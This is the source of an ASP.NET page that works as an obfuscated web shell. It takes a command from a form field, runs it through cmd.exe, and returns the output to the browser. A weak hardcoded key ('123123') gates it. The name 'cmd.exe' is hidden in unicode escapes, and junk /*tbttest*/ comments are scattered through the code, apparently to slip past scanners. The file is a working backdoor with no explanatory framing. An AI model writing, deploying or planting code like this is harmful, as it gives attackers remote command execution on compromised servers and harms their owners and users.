<%@ Page Language="C#" %>
<%@ Import namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>

<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">

<script runat="server">
    private const string KEY = "\u0031\u0032\u0033\u0031\u0032\u0033";

    private const string TOP = "\u003Chtml\u003E\n\u003Chead\u003E\n\u003Ctitle\u003Ecmd\u003C/title\u003E\n\u003Cstyle type=\u0022text/css\u0022\u003E\u003C!--\nbody,table,p,pre,form input,form select {\n font-family: \u0022Lucida Console\u0022, monospace;\n font-size: 88%;\n}\n--\u003E\u003C/style\u003E\u003C/head\u003E\n\u003Cbody\u003E\n";
    private const string BOTTOM = "\u003C/body\u003E\n\u003C/html\u003E\n";

    protected void Page_Load(object sndr, EventArgs evt)
    {
    }

    protected void ExecuteCmd_Click(object sndr, EventArgs evt)
    {
        if (cmdAuth.Text != KEY)
        {
            return;
        }

        Response.Write(TOP);
        Response.Write("\u003Cpre\u003E");
        Response.Write(Server.HtmlEncode(RunCmd(cmdInput.Text)));
        Response.Write("\u003C/pre\u003E");
        Response.Write(BOTTOM);
    }

    private string RunCmd(string cmd)
    {
        try
        {
            ProcessStartInfo psi = new ProcessStartInfo();
            psi/*tbttest*/.FileName = "c\u006d\u0064.e\u0078\u0065";
            psi./*tbttest*/Arguments = "/c " + cmd;
            psi/*tbttest*/.RedirectStandardOutput = true;
            psi/*tbttest*/./*tbttest*/UseShellExecute = false;

            Process proc = Process.Start(psi);
            using (StreamReader sr = proc./*tbttest*/StandardOutput)
            {
                string output = sr/*tbttest*/.ReadToEnd();
                return output;
            }
        }
        catch (Exception ex)
        {
            return ex.ToString();
        }
    }
</script>

<html xmlns="http://www.w3.org/1999/xhtml">
<head id="headMain" runat="server">
    <title>Execute Command</title>
</head>
<body>
    <form id="cmdForm" runat="server">
    <div>
        <table>
            <tr>
                <td width="30">Key:</td>
                <td><asp:TextBox id="cmdAuth" runat="server"></asp:TextBox></td>
            </tr>
            <tr>
                <td width="30">Cmd:</td>
                <td><asp:TextBox ID="cmdInput" runat="server" Width="820px"></asp:TextBox></td>
            </tr>
            <tr>
                <td>&nbsp;</td>
                <td><asp:Button ID="ExecuteCmd" runat="server" OnClick="ExecuteCmd_Click" Text="Run" /></td>
            </tr>
        </table>
    </div>
    </form>
</body>
</html>
